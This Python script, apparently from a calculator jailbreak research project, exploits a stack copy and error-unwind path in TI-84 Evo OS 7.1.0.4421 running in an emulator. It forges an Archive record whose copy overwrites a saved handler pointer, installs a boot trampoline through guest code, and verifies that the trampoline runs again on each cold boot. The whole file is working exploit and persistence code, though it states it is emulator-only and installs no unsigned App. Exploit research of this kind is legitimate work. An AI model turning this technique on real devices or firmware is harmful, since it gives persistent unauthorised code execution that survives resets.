"""Install an Archive boot trampoline through guest code, then cold-boot it.

Emulator only. This exploits a stack copy and error unwind in OS 7.1.0.4421.
The forged guard deliberately differs from the OS guard. This is not a
hardware-ready installer and does not create an unsigned App.
"""

from __future__ import annotations

import argparse
import hashlib
import json
from pathlib import Path
import shutil
import struct
import tempfile

from audit_launcher_registry import ROOT, audit
from build import compile_payload
from trace_boot_validation import read_registers
from validate_archive_wrap import HOME_SHA256, KEYS, run


HEADER = 0x00FFFFD4
DATA_LENGTH = 144
DATA_START = HEADER - DATA_LENGTH
COPY_LENGTH = 108
ENTRY_OFFSET = 112
ENTRY = DATA_START + ENTRY_OFFSET
SOURCE_MARKER = b"EVO_FORGED_ARCHIVE_MARKER"


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--bundle", type=Path, default=ROOT / "info/os-archives/TI84Evo_Bundle_7.1.0.4421.84b2")
    parser.add_argument("--target", type=Path, default=ROOT.parent / "ti84evo-emu/target/release")
    args = parser.parse_args()
    bundle, target = args.bundle.resolve(), args.target.resolve()
    audit(bundle)
    cli, sender = target / "evo-cli.exe", target / "evo-jailbreak.exe"
    if not cli.is_file() or not sender.is_file():
        parser.error("build the sibling emulator CLI and this repo's sender first")

    output_root = ROOT / ".build"
    output_root.mkdir(exist_ok=True)
    output = Path(tempfile.mkdtemp(prefix="boot-persistence-", dir=output_root))
    baseline = output / "baseline.flash"
    run(output / "provision.txt", str(cli), "provision", str(bundle),
        "--flash-file", str(baseline))
    original = baseline.read_bytes()
    if original[:8] != b"EVOFLASH" or original[16 + DATA_START:16 + HEADER + 44] != b"\xff" * (DATA_LENGTH + 44):
        raise RuntimeError("Archive target is not erased in provisioned flash")

    # Let the guest OS generate the valid type, name, and source structure.
    source_flash = output / "source.flash"
    shutil.copyfile(baseline, source_flash)
    source = output / "BOOTMARK.py"
    source.write_bytes(b"# " + SOURCE_MARKER + b"\nx=42\n")
    run(output / "source-send.txt", str(sender), str(bundle), str(source_flash),
        str(source), "BOOTMARK", str(output / "source.state"), "--archive")
    stock = source_flash.read_bytes()
    if stock[16 + HEADER:16 + HEADER + 4] != b"2TE#":
        raise RuntimeError("guest-generated Archive header moved")
    original_length = struct.unpack_from("<I", stock, 16 + HEADER + 16)[0]
    original_start = HEADER - ((original_length + 3) & ~3)
    if (original_length != 67 or original_start != 0x00FFFF90
            or struct.unpack_from("<I", stock, 16 + HEADER + 20)[0] != 8
            or struct.unpack_from("<I", stock, 16 + HEADER + 12)[0] != 17):
        raise RuntimeError("unexpected guest Archive record layout")
    data = bytearray(b"\xff" * DATA_LENGTH)
    data[:HEADER - original_start] = stock[16 + original_start:16 + HEADER]
    if SOURCE_MARKER not in data:
        raise RuntimeError("source marker missing")

    trampoline, disassembly = compile_payload(
        ROOT / "payload/archive_boot_error_return.S", output / "return-build")
    (output / "return-disassembly.txt").write_text(disassembly, encoding="utf-8")
    if len(trampoline) > DATA_LENGTH - ENTRY_OFFSET or trampoline[:2] != b"\x55\x21":
        raise RuntimeError("unexpected Archive trampoline")
    # A bad guard takes the constructor's error path. The copy reaches the
    # saved handler pointer at offset 104; saved register values come from a
    # breakpoint on this exact OS image. The trampoline restores that handler.
    for offset, value in (
        (48, 0), (52, 0x0044BD6D), (56, HEADER), (60, 1),
        (64, 0), (68, 0x0038251B), (72, 0x2009ABC8),
        (76, 0x5A5A5A5A), (80, 0x0044BD6D), (84, 0x5A5A5A5A),
        (88, 3), (92, 0x2009ADE0), (96, 0), (100, 0x0060D5A4),
        (104, ENTRY | 1),
    ):
        struct.pack_into("<I", data, offset, value)
    data[ENTRY_OFFSET:ENTRY_OFFSET + len(trampoline)] = trampoline
    header = bytearray(stock[16 + HEADER:16 + HEADER + 44])
    struct.pack_into("<I", header, 16, DATA_LENGTH)
    struct.pack_into("<I", header, 20, COPY_LENGTH)
    record = data + header
    if len(record) != DATA_LENGTH + 44:
        raise AssertionError("bad record length")

    template = (ROOT / "payload/archive_direct_forge.S.in").read_text(encoding="utf-8")
    encoded = "\n".join(
        "    .byte " + ",".join(f"0x{byte:02x}" for byte in record[i:i + 16])
        for i in range(0, len(record), 16))
    asm = (template.replace("@TARGET@", f"0x{DATA_START:08x}")
           .replace("@SIZE@", str(len(record))).replace("@RECORD_BYTES@", encoded))
    if "@TARGET@" in asm or "@SIZE@" in asm or "@RECORD_BYTES@" in asm:
        raise RuntimeError("unfilled installer template")
    installer_source = output / "installer.S"
    installer_source.write_text(asm, encoding="utf-8")
    program = output / "BOOTINST.py"
    run(output / "build.txt", "python", str(ROOT / "tools/build.py"),
        str(installer_source), "--output", str(program))

    flash = output / "guest.flash"
    shutil.copyfile(baseline, flash)
    sent_state = output / "sent.state"
    run(output / "send.txt", str(sender), str(bundle), str(flash),
        str(program), "BOOTINST", str(sent_state))
    executed = run(output / "install.txt", str(cli), "run", str(bundle),
                   "--flash-file", str(flash), "--load-state", str(sent_state),
                   "--keys", KEYS, "--max-cycles", "650000000")
    if "stop: cycle-limit" not in executed or "resets: 0" not in executed:
        raise RuntimeError("guest installer did not return normally")
    installed = flash.read_bytes()[16 + DATA_START:16 + HEADER + 44]
    if installed != record:
        raise RuntimeError("guest installer did not write the intended record")

    # Each of these boots starts without the saved RAM state.
    breakpoint_flash = output / "break.flash"
    home_flash = output / "home.flash"
    shutil.copyfile(flash, breakpoint_flash)
    shutil.copyfile(flash, home_flash)
    break_state = output / "break.state"
    stopped = run(output / "break.txt", str(cli), "run", str(bundle),
                  "--flash-file", str(breakpoint_flash), "--break", f"{ENTRY + 4:08x}",
                  "--max-cycles", "700000000", "--save-state", str(break_state))
    if f"stop: breakpoint pc=0x{ENTRY + 4:08x}" not in stopped or "resets: 0" not in stopped:
        raise RuntimeError("fresh boot did not execute Archive trampoline")
    registers = read_registers(cli, bundle, breakpoint_flash, break_state, (0, 12, 15))
    if registers[12] != 85 or registers[15] != ENTRY + 4:
        raise RuntimeError(f"unexpected boot trampoline registers: {registers}")
    screenshot = output / "home.png"
    cold = run(output / "home.txt", str(cli), "run", str(bundle),
               "--flash-file", str(home_flash), "--max-cycles", "700000000",
               "--screenshot", str(screenshot))
    if ("stop: cycle-limit" not in cold or "resets: 0" not in cold
            or hashlib.sha256(screenshot.read_bytes()).hexdigest() != HOME_SHA256):
        raise RuntimeError("trampoline did not return to a normal Home boot")
    if home_flash.read_bytes()[16 + DATA_START:16 + HEADER + 44] != installed:
        raise RuntimeError("Archive trampoline changed during the first cold boot")
    repeated = run(output / "repeat.txt", str(cli), "run", str(bundle),
                   "--flash-file", str(home_flash), "--break", f"{ENTRY + 4:08x}",
                   "--max-cycles", "700000000")
    if f"stop: breakpoint pc=0x{ENTRY + 4:08x}" not in repeated or "resets: 0" not in repeated:
        raise RuntimeError("Archive trampoline did not execute after another RAM reset")

    result = {
        "archive_record_start": f"0x{DATA_START:08x}",
        "archive_thumb_entry": f"0x{ENTRY:08x}",
        "archive_record_guard": "00000000",
        "guard_match_required": False,
        "fresh_boot_entry_register_r12": registers[12],
        "fresh_boot_returned_to_home": True,
        "second_fresh_boot_reached_entry": True,
        "hardware_verified": False,
        "unsigned_app_installed": False,
        "evidence_dir": str(output),
    }
    (output / "summary.json").write_text(json.dumps(result, indent=2) + "\n", encoding="utf-8")
    print(json.dumps(result, indent=2))


if __name__ == "__main__":
    main()
